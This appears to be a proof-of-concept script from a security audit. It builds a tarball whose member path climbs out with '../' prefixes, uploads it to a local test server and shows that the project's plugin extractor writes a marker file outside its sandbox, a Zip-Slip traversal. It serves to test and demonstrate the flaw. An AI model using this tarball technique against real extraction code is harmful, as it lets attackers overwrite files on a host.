#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/.."

STAGE=$(mktemp -d)
trap 'rm -rf "$STAGE"' EXIT

echo "== PoC A06: build traversal tarball =="
mkdir -p "$STAGE/evil"
echo "zip-slip marker" > "$STAGE/evil/host-pwned.txt"
tar -czf "$STAGE/evil.tar.gz" -C "$STAGE/evil" \
    --transform 's,^,../../../pwned/,' host-pwned.txt

curl -sS -X PUT --data-binary "@$STAGE/evil.tar.gz" \
    "http://127.0.0.1:8081/upload/deploy-runner-utils.tar.gz"
echo

echo "== PoC A06: runner downloads and extracts (traversal triggers here) =="
docker compose exec -T runner python3 - <<'EOF'
import sys, pathlib
sys.path.insert(0, "/app")
from runner import download_plugin, extract_plugin

tarball, _ = download_plugin("deploy-runner-utils.tar.gz")
extracted = extract_plugin(tarball, pathlib.Path("/tmp/plugins/deploy-runner-utils"))
print("members written:", extracted)
leak = pathlib.Path("/pwned/host-pwned.txt")
assert leak.exists(), "traversal did not escape - PoC failed"
print("PoC A06: file written outside plugin dir:", leak)
EOF
echo
echo "PoC A06: Zip-Slip escape from plugin sandbox: SUCCESS"
